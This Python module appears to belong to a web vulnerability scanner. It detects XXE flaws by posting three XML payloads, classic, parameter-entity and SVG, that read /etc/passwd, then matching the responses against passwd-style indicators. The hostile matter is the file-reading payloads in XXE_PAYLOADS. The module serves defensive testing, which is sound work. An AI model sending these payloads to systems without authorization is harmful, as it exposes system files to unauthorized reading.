"""XXE Check - detect XML External Entity processing vulnerabilities."""

import requests
from scanner.models import Finding, create_session

# XML/XXE test payloads
XXE_PAYLOADS = [
    # Classic XXE
    '''<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>''',
    # XXE with parameter entities
    '''<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  %xxe;
]>
<root>test</root>''',
    # XXE via SVG
    '''<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg>&xxe;</svg>''',
]

XXE_INDICATORS = [
    'root:',
    '/bin/bash',
    '/usr/bin',
    'nobody:',
    'daemon:',
]

CONTENT_TYPES_XML = [
    'application/xml',
    'text/xml',
    'application/soap+xml',
    'application/xhtml+xml',
]


def run(url, session, verbose=False):
    """Test XML endpoints for XXE vulnerabilities.

    Note: Full XXE detection often requires out-of-band (OOB) callbacks.
    This check covers error/response-based detection and XML endpoint discovery.
    """
    findings = []

    # Check if the page links to XML endpoints or APIs
    try:
        r = session.get(url, timeout=15)

        # Check if this endpoint accepts XML
        ct = r.headers.get('Content-Type', '').lower()
        for xml_ct in CONTENT_TYPES_XML:
            if xml_ct in ct or ct.startswith(xml_ct):
                # Endpoint returns XML - test it
                for payload in XXE_PAYLOADS:
                    try:
                        xxe_r = session.post(url, data=payload,
                                             headers={'Content-Type': 'application/xml'},
                                             timeout=15)
                        body = xxe_r.text
                        if any(indicator in body for indicator in XXE_INDICATORS):
                            findings.append(Finding(
                                'CRITICAL',
                                'XXE Vulnerability Detected',
                                'The server processed XML with external entities, '
                                'successfully reading local files.',
                                f'URL: {url}\nContent-Type: {ct}\nResponse snippet: {body[:300]}',
                                'Disable external entity processing in your XML parser. '
                                'Use JSON where possible.'
                            ))
                            return findings
                    except requests.RequestException:
                        continue

                # XML endpoint found but XXE not confirmed
                findings.append(Finding(
                    'INFO',
                    'XML endpoint detected - manual XXE testing recommended',
                    'The server returns XML content. Manual testing is needed to confirm XXE.',
                    f'URL: {url}\nContent-Type: {ct}',
                    'Ensure external entity processing is disabled in XML parsers.'
                ))
    except requests.RequestException as e:
        findings.append(Finding(
            'INFO',
            'XXE check error',
            f'Could not complete XXE check: {str(e)}',
            str(e),
            'Ensure the target is reachable.'
        ))

    return findings


def check_xxe(url, timeout=15):
    """Wrapper for vulnscanner.py entry point."""
    session = create_session()
    return run(url, session, verbose=False)
